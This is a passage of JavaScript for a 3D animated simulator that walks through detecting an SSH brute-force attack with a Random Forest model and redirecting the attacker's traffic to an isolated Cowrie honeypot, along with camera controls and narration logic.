  SIM.anim.push(t => { scan.material.opacity = 0.08 + Math.abs(Math.sin(t * 2.5)) * 0.18; });
  label('PACKET CAPTURE · SCAPY', -11.8, 2.6);
  // feature extraction: a processing unit and a holographic table of the flow's features
  simBox(3.4, 1.0, 1.6, 0x111c2e, -3, 0.66, -3.4, g, {r: 0.06}); simBox(3.2, 0.03, 0.04, 0, -3, 0.9, -2.58, g, {mat: edge, noShadow: true});
  sc.feat = simHolo(g, 4.4, 2.6, -3, 2.6, -3.1, 0, 900);
  label('FEATURE EXTRACTION', -5.6, -0.4);
  // Random Forest: a wireframe core inside a ring of 24 tree nodes, plus a holographic vote panel
  simCyl(1.4, 1.6, 0.4, 0x111c2e, 5, 0.36, 0, g, 32);
  const core = simAdd(new T.Mesh(new T.IcosahedronGeometry(0.9, 1), new T.MeshBasicMaterial({color: 0xa5b4fc, wireframe: true})), 5, 1.9, 0, g, {noShadow: true});
  const coreIn = simAdd(new T.Mesh(new T.IcosahedronGeometry(0.55, 0), new T.MeshStandardMaterial({color: 0x6366f1, emissive: 0x6366f1, emissiveIntensity: 0.6, flatShading: true})), 5, 1.9, 0, g, {noShadow: true});
  sc.nodes = simGroup(g, 5, 1.9, 0); sc.nodeMs = [];
  for (let i = 0; i < 24; i++) { const a = i / 24 * Math.PI * 2; sc.nodeMs.push(simAdd(new T.Mesh(new T.SphereGeometry(0.07, 10, 8), new T.MeshBasicMaterial({color: 0x7dd3fc})), Math.cos(a) * 2.2, Math.sin(i * 1.7) * 0.25, Math.sin(a) * 2.2, sc.nodes, {noShadow: true})); }
  SIM.anim.push(t => { core.rotation.y = t * 0.4; core.rotation.x = t * 0.2; coreIn.rotation.y = -t * 0.6; });
  sc.vote = simHolo(g, 3.6, 2.2, 5, 4.4, 0.4, 0, 800);
  label('RANDOM FOREST · 200 TREES', 2.6, 3.6);
  // risk lanes: three slim gates with coloured light strips
  sc.lanes = {low: 2.4, medium: 0, high: -2.4};
  Object.entries(sc.lanes).forEach(([k, z]) => {
    const col = SIM_RISK[k], lit = new T.MeshBasicMaterial({color: col});
    [-0.8, 0.8].forEach(dz => simBox(0.12, 2.0, 0.12, 0x1e293b, 11.5, 1.0, z + dz, g));
    simBox(0.14, 0.12, 1.75, 0x1e293b, 11.5, 2.0, z, g); simBox(0.16, 0.04, 1.5, 0, 11.5, 1.92, z, g, {mat: lit, noShadow: true});
    simBox(5, 0.02, 0.08, 0, 14.2, 0.19, z, g, {mat: lit, noShadow: true});
    simSign(k.toUpperCase(), 1.2, 0.3, 'transparent', '#' + col.toString(16).padStart(6, '0'), g, 11.5, 2.3, z, Math.PI / 2, 700);
  });
  label('RISK CLASSIFICATION', 11.4, 4.2);
  const FEAT = [['Flow duration', '1.82 s'], ['Fwd packets', '24'], ['Bwd packets', '19'], ['Bytes / s', '3,412'], ['Packet length mean', '142 B'], ['SYN flags', '1'], ['Fwd IAT mean', '0.07 s'], ['Dst port', '22']];
  const P = [simV(-16, 1.8, 0), simV(-10, 1.0, 0), simV(-3, 1.0, -1.2), simV(3.2, 1.2, 0), simV(5, 1.9, 0)];
  sc.tick = (dt, step, el) => {
    const t = el / 1000, inCore = step === 4;
    // feature table: rows light up one by one
    const fk = 'f' + Math.floor(t * 2) % 9;
    if (sc.feat.key !== fk) { sc.feat.key = fk; simHoloBg(sc.feat, 'Flow #1042 · 185.220.101.45 → :22'); const x = sc.feat.x, hi = Math.floor(t * 2) % 9;
      FEAT.forEach(([k, v], i) => { const y = 80 + i * 52; if (i === hi) { x.fillStyle = 'rgba(56,189,248,.22)'; x.fillRect(12, y - 22, 876, 44); }
        x.fillStyle = '#94A3B8'; x.font = '400 24px Poppins, sans-serif'; x.fillText(k, 24, y); x.fillStyle = '#E2E8F0'; x.font = '600 24px "JetBrains Mono", monospace'; x.fillText(v, 520, y); });
      x.fillStyle = '#64748B'; x.font = '400 20px Poppins, sans-serif'; x.fillText('+ 13 more features (21 in total, CIC-IDS2017)', 24, 80 + 8 * 52 + 4); sc.feat.tex.needsUpdate = true; }
    // vote panel: probabilities grow, then the risk result appears
    const k = Math.min(1, inCore ? el / 3000 : 0), vk = 'v' + Math.round(k * 20);
    if (sc.vote.key !== vk) { sc.vote.key = vk; simHoloBg(sc.vote, `Random Forest · ${(S.system || {}).n_estimators || 100} trees`); const x = sc.vote.x;
      [['Low', 0.0, '#22C55E'], ['Medium', 0.16, '#F59E0B'], ['High', 0.84, '#EF4444']].forEach(([n, pr, col], i) => { const y = 100 + i * 62;
        x.fillStyle = '#94A3B8'; x.font = '400 24px Poppins, sans-serif'; x.fillText(n, 24, y); x.fillStyle = 'rgba(148,163,184,.18)'; x.fillRect(150, y - 14, 470, 28);
        x.fillStyle = col; x.fillRect(150, y - 14, 470 * pr * k, 28); x.fillStyle = '#E2E8F0'; x.font = '600 22px "JetBrains Mono", monospace'; x.fillText((pr * k).toFixed(2), 640, y); });
      if (k >= 1) { simSfx('score'); x.fillStyle = '#F87171'; x.font = '700 34px Poppins, sans-serif'; x.fillText('Risk 92 / 100  →  HIGH', 24, 312); x.fillStyle = '#E2E8F0'; x.font = '600 26px Poppins, sans-serif'; x.fillText('Attack-type model  →  Brute Force', 24, 372); }
      else { x.fillStyle = '#64748B'; x.font = '400 22px Poppins, sans-serif'; x.fillText(inCore ? 'Trees voting…' : 'Waiting for a flow…', 24, 312); }
      sc.vote.tex.needsUpdate = true; }
    sc.nodes.rotation.y += dt * (inCore ? 0.8 : 0.2);
    sc.nodeMs.forEach((m, i) => { m.material.color.setHex(inCore && k > 0.3 && i % 6 !== 0 ? 0xf87171 : 0x7dd3fc); });   // most trees vote High
    if ((sc.spawn -= dt) <= 0) {   // packets: white until the model scores them, then their risk colour and lane
      const r = Math.random(), risk = r < 0.4 ? 'high' : r < 0.72 ? 'medium' : 'low', z = sc.lanes[risk];
      const pts = step === 3 ? P.slice(0, 3).concat([simV(-3, 1.0, -2.6)]) : [...P, simV(9.5, 1.0, z), simV(16.5, 1.0, z)];
      simMover('data', pts, simPacketMesh(g, 0xffffff, 0.2), 6, {risk, onPoint: (p, i) => { if (i === 4) simColour(p, p.risk); const atCore = SIM.step === 4 && SIM.lastShot !== 'd_lanes'; if (SIM.step === 3 ? (i === 1 || i === 2) : atCore && i === 4) simSfx('capture'); if (i === 5 && !atCore) simSfx('lane'); }});
      sc.spawn = 0.4;
    }
  };
  sc.shots = {d_portal: [simV(-23, 5.5, 7.5), simV(-12, 1.2, -0.5)], d_capture: [simV(-6.5, 4.0, 6), simV(-10, 1.4, 0)], d_features: [simV(-0.5, 3.6, 4.6), simV(-3, 2.2, -2.8)],
    d_core: [simV(10, 6, 9), simV(5, 2.4, 0.2)], d_lanes: [simV(19, 6, 8), simV(13, 1.2, 0)], over: [simV(0, 22, 22), simV(-1, 0, 0)]};
}

// Scene 5: the defence zone, in the same dark network style as the data world:
// SSH traffic → firewall gateway → production SSH racks, or the isolated Cowrie decoy once the rule is met
function simDefence(g, sc) {
  const T = SIM.T;
  simBox(80, 0.2, 56, 0x050b16, 0, -0.1, 0, g, {noShadow: true});
  const grid = new T.GridHelper(80, 80, 0x0f2f55, 0x0a1d36); grid.position.y = 0.01; g.add(grid);
  const lit = c => new T.MeshBasicMaterial({color: c});
  const line = (a, b, c = 0x38bdf8, w = 0.12) => { const m = simBox(a.distanceTo(b), 0.03, w, 0, (a.x + b.x) / 2, 0.06, (a.z + b.z) / 2, g, {mat: lit(c), noShadow: true}); m.rotation.y = -Math.atan2(b.z - a.z, b.x - a.x); };
  const plat = (x, z, w, d, c) => { simBox(w, 0.16, d, 0x0c1a2e, x, 0.08, z, g, {r: 0.04});
    [[0, d / 2, w, 0.03], [0, -d / 2, w, 0.03], [w / 2, 0, 0.03, d], [-w / 2, 0, 0.03, d]].forEach(([a, b, ww, dd]) => simBox(ww, 0.02, dd, 0, x + a, 0.17, z + b, g, {mat: lit(c), noShadow: true})); };
  const label = (text, x, z, color = '#7DD3FC', w = 4.4) => simSign(text, w, 0.34, 'transparent', color, g, x, 0.19, z, 0, 700).rotation.x = -Math.PI / 2;
  // paths: ingress → gate, then one branch to production, one to the decoy
  line(simV(-22, 0, 0), simV(-4, 0, 0)); line(simV(-4, 0, 0), simV(4, 0, 6), 0x22c55e); line(simV(4, 0, 6), simV(7.5, 0, 6), 0x22c55e);
  line(simV(-4, 0, 0), simV(4, 0, -6), 0xef4444); line(simV(4, 0, -6), simV(7.5, 0, -6), 0xef4444);
  label('INBOUND SSH · PORT 22', -17, 1.0);
  // firewall gateway: slim dark frame, orange light strips, a holographic route display
  const orange = lit(0xf97316);
  [-1.6, 1.6].forEach(z => { simBox(0.35, 3.2, 0.35, 0x111c2e, -4, 1.6, z, g); simBox(0.04, 2.9, 0.04, 0, -3.8, 1.6, z * 0.88, g, {mat: orange, noShadow: true}); });
  simBox(0.45, 0.35, 3.6, 0x111c2e, -4, 3.3, 0, g); simBox(0.47, 0.04, 3.3, 0, -3.8, 3.13, 0, g, {mat: orange, noShadow: true});
  sc.barrier = simBox(0.06, 0.06, 2.9, 0, -3.8, 0.9, 0, g, {mat: orange, noShadow: true});
  sc.ruleLamp = simAdd(new T.Mesh(new T.SphereGeometry(0.14, 16, 12), new T.MeshBasicMaterial({color: 0x22c55e})), -4, 3.75, 0, g, {noShadow: true});
  sc.route = simHolo(g, 3.6, 1.2, -4, 4.8, 0, Math.PI / 2 - 0.4, 720);
  label('FIREWALL · IPTABLES', -6.3, 2.4, '#FDBA74');
  // a cluster of server racks on a platform
  const racks = (x, z, c) => { for (let i = 0; i < 4; i++) { simBox(0.8, 2.2, 0.8, 0x0f172a, x - 1.35 + i * 0.9, 1.26, z, g, {r: 0.04});
    for (let r = 0; r < 6; r++) simBox(0.5, 0.03, 0.02, 0, x - 1.35 + i * 0.9, 0.5 + r * 0.3, z + 0.41, g, {mat: lit(c), noShadow: true}); } };
  plat(10.5, 6, 6, 4, 0x22c55e); racks(10.5, 6, 0x22c55e);
  label('PRODUCTION SSH · :22', 8.4, 8.6, '#86EFAC');
  // middle lane for Medium: a monitoring station where reconnaissance is logged, then allowed on to SSH
  line(simV(-4, 0, 0), simV(6.2, 0, 0), 0xf59e0b); line(simV(9.8, 0, 0), simV(10.5, 0, 4), 0xf59e0b, 0.06);
  plat(8, 0, 3.6, 2.6, 0xf59e0b);
  simBox(1.4, 0.9, 0.7, 0x0f172a, 8, 0.62, -0.4, g, {r: 0.05});
  sc.mon = simAdd(new T.Mesh(new T.TorusGeometry(0.75, 0.04, 8, 48), new T.MeshBasicMaterial({color: 0xf59e0b})), 6.4, 0.85, 0, g, {noShadow: true});
  sc.mon.rotation.y = Math.PI / 2;   // stands across the Medium lane
  sc.monScr = simHolo(g, 3.0, 1.0, 8, 2.3, -0.2, 0, 640);
  label('MONITORED · MEDIUM', 6.2, 1.9, '#FCD34D', 3.4);
  plat(10.5, -6, 6, 4, 0xef4444); racks(10.5, -6, 0xef4444);
  // the decoy is isolated: an amber glass cube around its racks
  const cube = new T.Mesh(new T.BoxGeometry(6.4, 3.0, 4.4), new T.MeshBasicMaterial({color: 0xef4444, transparent: true, opacity: 0.07, depthWrite: false}));
  cube.position.set(10.5, 1.66, -6); g.add(cube);
  const edges = new T.LineSegments(new T.EdgesGeometry(new T.BoxGeometry(6.4, 3.0, 4.4)), new T.LineBasicMaterial({color: 0xf87171})); edges.position.copy(cube.position); g.add(edges);
  SIM.anim.push(t => { cube.material.opacity = 0.05 + Math.abs(Math.sin(t * 1.2)) * 0.05; });
  label('COWRIE DECOY · :2222 · ISOLATED', 7.6, -3.4, '#FCA5A5', 5.6);
  // the recorded session, on a screen in front of the decoy
  sc.term = simCanvas(400, 240); simScreenMesh(sc.term, 3.6, 2.16, g, 16.6, 2.4, -3.0, -0.6);
  simCyl(0.06, 0.06, 1.4, 0x1e293b, 16.6, 0.7, -3.0, g, 8);
  const toSSH = [simV(4, 0.7, 6), simV(9, 0.7, 6)], toCW = [simV(4, 0.7, -6), simV(9, 0.7, -6)], toMon = [simV(6.4, 0.7, 0), simV(8.6, 0.7, 0), simV(10.5, 0.7, 4.2)];
  sc.tick = (dt, step, el) => {
    const on = SIM.highN >= SIM_REDIRECT_AFTER;
    if (on !== sc.lastOn) { if (on && sc.lastOn === false && step === 5) simSfx('lock'); sc.lastOn = on; }
    sc.ruleLamp.material.color.setHex(on ? 0xef4444 : 0x22c55e);
    sc.barrier.position.y += ((on ? 2.2 : 0.9) - sc.barrier.position.y) * Math.min(1, dt * 3);
    const rk = 'r' + on + Math.min(SIM.highN, SIM_REDIRECT_AFTER);
    if (sc.route.key !== rk) { sc.route.key = rk; simHoloBg(sc.route, 'Firewall rule'); const x = sc.route.x;
      x.font = '600 30px "JetBrains Mono", monospace';
      if (on) { x.fillStyle = '#FBBF24'; x.fillText('185.220.101.45 → :2222', 20, 100); x.fillStyle = '#94A3B8'; x.font = '400 22px Poppins, sans-serif'; x.fillText('others → :22 (unchanged)', 20, 150); }
      else { x.fillStyle = '#4ADE80'; x.fillText('all SSH → :22', 20, 100); x.fillStyle = '#94A3B8'; x.font = '400 22px Poppins, sans-serif'; x.fillText('High flows from this IP: ' + Math.min(SIM.highN, SIM_REDIRECT_AFTER) + ' / 3', 20, 150); }
      sc.route.tex.needsUpdate = true; }
    const lines = step === 6 ? Math.max(0, Math.min(SIM_TERM.length, Math.floor((el - 3000) / 450))) : 0;   // starts once the camera is at the screen
    if (step === 6 && el > 3000 && lines < SIM_TERM.length && Math.random() < dt * 10) simSfx('type'); sc.lastLines = lines;
    simTermScreen(sc.term, lines);
    sc.mon.scale.setScalar(sc.mon.scale.x + (1 - sc.mon.scale.x) * Math.min(1, dt * 4));
    const mk = 'm' + SIM.medN;
    if (sc.monScr.key !== mk) { sc.monScr.key = mk; simHoloBg(sc.monScr, 'Medium · monitored'); const x = sc.monScr.x;
      x.fillStyle = '#FCD34D'; x.font = '600 28px "JetBrains Mono", monospace'; x.fillText(SIM.medN + ' recon flows logged', 20, 100);
      x.fillStyle = '#94A3B8'; x.font = '400 20px Poppins, sans-serif'; x.fillText('allowed · alert recorded · watched', 20, 150); sc.monScr.tex.needsUpdate = true; }
    if ((sc.spawn -= dt) <= 0) {   // SSH connections arrive already scored by the model (red / amber / green)
      const r = Math.random(), risk = r < 0.42 ? 'high' : r < 0.74 ? 'medium' : 'low';
      simMover('defence', [simV(-22, 0.7, 0), simV(-4.4, 0.7, 0)], simPacketMesh(g, SIM_RISK[risk], 0.22), 6, {risk, onPoint: (p, i) => {
        if (i !== 1) return;   // at the gate: count High flows, redirect only once the rule is met
        if (SIM.step === 5) simSfx('lane'); if (p.risk === 'high') p.n = ++SIM.highN;
        p.pts.push(...(p.risk === 'high' && p.n > SIM_REDIRECT_AFTER ? toCW : p.risk === 'medium' ? toMon : toSSH).map(v => v.clone()));
        if (p.risk === 'medium') p.onPoint = (q, j) => { if (j === 2) { SIM.medN++; sc.mon.scale.setScalar(1.5); } };   // passes the MONITOR ring
      }});
      sc.spawn = 0.55;
    }
  };
  sc.shots = {f_wide: [simV(-12, 13, 17), simV(3, 1, 0)], f_gate: [simV(-2, 12, 17.5), simV(3.5, 1, 0)], f_cowrie: [simV(17, 7, 3.5), simV(10.5, 1.4, -5.5)], f_term: [simV(13.2, 2.7, 2.0), simV(16.6, 2.4, -3.0)], over: [simV(-8, 22, 26), simV(2, 0, 0)]};
}

// ─── camera input: drag rotates around the shot (limited), wheel moves closer / further (limited) ───
// Free camera for explaining: any drag, scroll or key takes over the camera and pauses the story.
// Left-drag rotates, right-drag (or Shift+drag) moves, scroll zooms; WASD / arrows move, Q / E rotate, + / - zoom.
function simFreeOn() {
  const f = SIM.free;
  if (f.on) return;
  const off = SIM.camera.position.clone().sub(SIM.cam.look);
  f.target.copy(SIM.cam.look); f.dist = off.length(); f.yaw = Math.atan2(off.x, off.z); f.pitch = Math.asin(Math.max(-1, Math.min(1, off.y / f.dist)));
  f.on = true; SIM.playing = false; simPlayLabel();
  $('sim-free').setAttribute('aria-pressed', 'true'); $('sim-free-hint').hidden = false;
  clearTimeout(SIM.hintT); SIM.hintT = setTimeout(() => { $('sim-free-hint').hidden = true; }, 3500);   // short hint, then out of the way
}
function simFreeOff() { SIM.free.on = false; $('sim-free').setAttribute('aria-pressed', 'false'); $('sim-free-hint').hidden = true; }
function simPan(dx, dz) {   // move the look-at point along the ground, relative to where the camera faces
  const f = SIM.free, k = f.dist * 0.0018, fw = simV(-Math.sin(f.yaw), 0, -Math.cos(f.yaw)), rt = simV(Math.cos(f.yaw), 0, -Math.sin(f.yaw));
  f.target.addScaledVector(rt, -dx * k).addScaledVector(fw, dz * k);
}
function simInput(el) {
  let down = null;
  el.addEventListener('contextmenu', e => e.preventDefault());
  el.addEventListener('pointerdown', e => { if (e.target.closest('button')) return; down = {x: e.clientX, y: e.clientY, pan: e.button === 2 || e.shiftKey}; el.setPointerCapture(e.pointerId); });
  el.addEventListener('pointermove', e => {
    if (!down) return;
    const dx = e.clientX - down.x, dy = e.clientY - down.y; down.x = e.clientX; down.y = e.clientY;
    if (!dx && !dy) return;
    simFreeOn();
    const f = SIM.free;
    if (down.pan) simPan(dx, dy);
    else { f.yaw -= dx * 0.006; f.pitch = Math.min(1.5, Math.max(-0.2, f.pitch + dy * 0.005)); }
  });
  el.addEventListener('pointerup', () => { down = null; });
  el.addEventListener('wheel', e => { e.preventDefault(); simFreeOn(); SIM.free.dist = Math.min(90, Math.max(0.8, SIM.free.dist * (1 + Math.sign(e.deltaY) * 0.1))); }, {passive: false});
  document.addEventListener('keydown', e => {
    if (S.page !== 'simulator' || e.target.closest('input, textarea, select, [contenteditable]') || e.ctrlKey || e.metaKey || e.altKey) return;
    const k = e.key.toLowerCase(), move = {w: [0, 40], arrowup: [0, 40], s: [0, -40], arrowdown: [0, -40], a: [40, 0], arrowleft: [40, 0], d: [-40, 0], arrowright: [-40, 0]}[k];
    if (!move && !['q', 'e', '+', '=', '-', '_'].includes(k)) return;
    e.preventDefault(); simFreeOn();
    const f = SIM.free;
    if (move) simPan(...move);
    else if (k === 'q') f.yaw += 0.12; else if (k === 'e') f.yaw -= 0.12;
    else f.dist = Math.min(90, Math.max(0.8, f.dist * (k === '-' || k === '_' ? 1.12 : 0.89)));
  });
}
function simResize() {
  if (!SIM.renderer) return;
  const el = $('sim-stage'), w = el.clientWidth, h = el.clientHeight;
  if (!w || !h) return;
  SIM.camera.aspect = w / h; SIM.camera.updateProjectionMatrix(); SIM.renderer.setSize(w, h);
}

// ─── chapters: switch scenes with a fade, then play the chapter's shots ───
function simShowScene(name) {
  Object.entries(SIM.scenes).forEach(([k, s]) => { s.group.visible = k === name; if (k !== name) { s.movers.forEach(simDropMover); s.movers = []; } });
  const sc = SIM.scenes[name], dark = name === 'data' || name === 'defence';
  SIM.scene.background = new SIM.T.Color(sc.bg); SIM.scene.fog = name === 'world' ? null : new SIM.T.Fog(sc.bg, dark ? 25 : 45, dark ? 60 : 110);
  SIM.hemi.intensity = dark ? 0.35 : name === 'office' ? 0.75 : name === 'world' ? 0.55 : 0.65; SIM.sun.intensity = dark ? 0.25 : name === 'office' ? 0.45 : name === 'world' ? 0.9 : 0.7;
  SIM.current = name;
  simPrewarm(sc);   // traffic is already flowing when we arrive, no empty start
  const [pos, look] = sc.shots[SIM_STEPS[SIM.step].shots[0][1]];
  SIM.cam.pos.copy(pos); SIM.cam.look.copy(look);   // a new place: start at its first shot, no fly-over from the old one
}
function simOnStep() {
  const st = SIM_STEPS[SIM.step], fade = $('sim-fade');
  SIM.medN = 0;
  SIM.highN = SIM.step >= 6 ? SIM_REDIRECT_AFTER : 0;   // from the honeypot chapter on, the rule is already met
  $('sim-done').hidden = true;
  const enter = () => {
    if (SIM.current !== st.scene) simShowScene(st.scene);
    else if (SIM.step === 4) simPrewarm(SIM.scenes.data, 66);   // Random Forest: packets are already arriving at the core, so the data sound starts at once
    const hud = $('sim-hud'); hud.classList.remove('flash'); void hud.offsetWidth; hud.classList.add('flash');   // new chapter: the top-left label lights up briefly
  };
  clearTimeout(SIM.fadeT);
  simSfx(SIM.current && SIM.current !== st.scene ? 'whoosh' : 'chapter');
  if (SIM.current && SIM.current !== st.scene) {
    fade.classList.toggle('white', st.scene === 'data');   // into the computer: a bright flash
    fade.classList.add('on');
    SIM.fadeT = setTimeout(() => { enter(); fade.classList.remove('on'); }, 420);
  } else enter();
}

function simLoop() {
  cancelAnimationFrame(SIM.raf);
  const frame = now => {
    if (S.page !== 'simulator') { SIM.raf = 0; SIM.humFor = ''; simAmbient(null); return; }   // stop drawing (and the hum) when another page is open
    SIM.raf = requestAnimationFrame(frame);
    const dt = Math.min(0.05, (now - (SIM.last || now)) / 1000); SIM.last = now;
    simTick(now, dt);
    SIM.renderer.render(SIM.scene, SIM.camera);
  };
  SIM.last = 0; SIM.raf = requestAnimationFrame(frame);
}
function simTick(now, dt) {
  if (SIM.current === 'world' && SIM.playing && (SIM.pingT = (SIM.pingT || 0) - dt) <= 0) { simSfx('ping'); SIM.pingT = 1.6; }   // attacker beacon
  const time = now / 1000, step = SIM.step, st = SIM_STEPS[step];
  // auto-play
  if (SIM.playing) SIM.pausedAt = now - SIM.stepStart; else SIM.stepStart = now - SIM.pausedAt;
  const el = SIM.pausedAt, bar = document.querySelector('#sim-steps li.on .bar'); if (bar) bar.style.width = Math.min(100, el / SIM_STEP_MS * 100) + '%';
  if (SIM.playing && el >= SIM_STEP_MS) {
    if (step < SIM_STEPS.length - 1) { simGo(step + 1); return; }
    SIM.playing = false; SIM.pausedAt = SIM_STEP_MS; simPlayLabel();
  }
  const name = SIM.current; if (!name) return;
  const sc = SIM.scenes[name];
  sc.anim.forEach(f => f(time));
  const shotNow = SIM.overview ? 'over' : st.shots.filter(([t]) => el >= t).pop()[1];
  if (st.scene === name) sc.tick && sc.tick(dt, step, el, shotNow);
  sc.movers = sc.movers.filter(p => { if (simStepMover(p, dt)) { p.mesh.rotation.y += dt * 2; return true; } simDropMover(p); return false; });
  // HUD, legend, redirect rule, mission complete
  const hud = `Chapter <b>${step + 1} / ${SIM_STEPS.length}</b> · ${esc(st.name)} · <b>${esc(st.stage)}</b>`;
  if ($('sim-hud').dataset.html !== hud) { $('sim-hud').innerHTML = hud; $('sim-hud').dataset.html = hud; }
  $('sim-legend').hidden = !['world', 'data', 'defence'].includes(name);
  const rule = $('sim-rule');
  if (name === 'defence') {
    const n = Math.min(SIM.highN, SIM_REDIRECT_AFTER), on = SIM.highN >= SIM_REDIRECT_AFTER;
    const html = `Redirect rule · ${SIM_ATTACKER.ip} · <b>${n} / ${SIM_REDIRECT_AFTER}</b> High flows in 60 s · ${on ? '<span class="on">met → Cowrie :2222</span>' : 'not met, SSH still allowed'}`;
    if (rule.dataset.html !== html) { rule.innerHTML = html; rule.dataset.html = html; }
    rule.hidden = false;
  } else rule.hidden = true;
  const done = $('sim-done');
  if (step === 7 && el > 3200 && done.hidden) {
    done.innerHTML = '<h5>Mission complete</h5><div>Threat detected (ML · High · Brute Force)</div><div>SSH traffic redirected to the honeypot</div><div>Evidence recorded (6 logins · 11 commands)</div><div>Alert sent · report ready</div><p>Simulated scenario: the redirect happened because the rule (3 High flows in 60 s) was met.</p>';
    done.hidden = false; simSfx('success');
  }
  // camera: fly to the current shot (or the scene overview); drag / wheel adjust around it
  if (st.scene !== name) return;   // waiting for the fade into the next scene
  const shot = SIM.overview ? 'over' : st.shots.filter(([t]) => el >= t).pop()[1], [pos, look] = sc.shots[shot], c = SIM.cam;
  if (shot !== SIM.lastShot) { if (shot === 'w_attacker') simSfx('threat'); SIM.lastShot = shot; }   // camera reaches the attacker: short attack warning
  if (SIM.humFor !== name + SFX.on + simAudioReady() + step) { SIM.humFor = name + SFX.on + simAudioReady() + step; simAmbient(name); }
  const k = Math.min(1, dt * (shot === 'o_monitor' || shot === 'b_enter' ? 1.2 : shot === 'w_dive' ? 2.2 : shot === 'w_enter' ? 3.2 : 1.6));
  if (SIM.free.on) {   // free camera: orbit around the chosen point
    const f = SIM.free, cp = Math.cos(f.pitch);
    c.look.lerp(f.target, Math.min(1, dt * 10));
    SIM.camera.position.set(c.look.x + Math.sin(f.yaw) * cp * f.dist, c.look.y + Math.sin(f.pitch) * f.dist, c.look.z + Math.cos(f.yaw) * cp * f.dist);
    SIM.camera.lookAt(c.look); c.pos.copy(SIM.camera.position);
  } else {
    c.pos.lerp(pos, k); c.look.lerp(look, k);
    SIM.camera.position.copy(c.pos); SIM.camera.lookAt(c.look);
  }
  SIM.sun.position.set(c.look.x - 14, 30, c.look.z + 18); SIM.sun.target.position.copy(c.look);
  // narration caption, typed out
  const plain = st.say.replace(/<[^>]+>/g, '');
  SIM.typed = Math.min(plain.length, (SIM.typed || 0) + dt * 50);
  const bubble = $('sim-bubble'), shown = Math.floor(SIM.typed), html = '<span class="who">Analyst</span>' + (shown >= plain.length ? st.say : esc(plain.slice(0, shown)));
  bubble.hidden = SIM.free.on;   // free view: you explain, so the caption steps aside
  if (bubble.dataset.html !== html) { bubble.innerHTML = html; bubble.dataset.html = html; }
}

// Fill a scene with traffic before showing it: run its packet spawner for ~2 s silently.
// Short enough that no packet reaches a decision point (the firewall rule count stays at 0).
function simPrewarm(sc, steps = 56) {
  if (!sc.tick) return;
  SIM.prewarm = true;
  try {
    for (let k = 0; k < steps; k++) {   // default 2.8 s: packets fill the path right up to the gate, none passes it yet
      sc.tick(0.05, SIM.step, 0);
      sc.movers = sc.movers.filter(p => simStepMover(p, 0.05) || (simDropMover(p), false));
    }
  } finally { SIM.prewarm = false; }
}
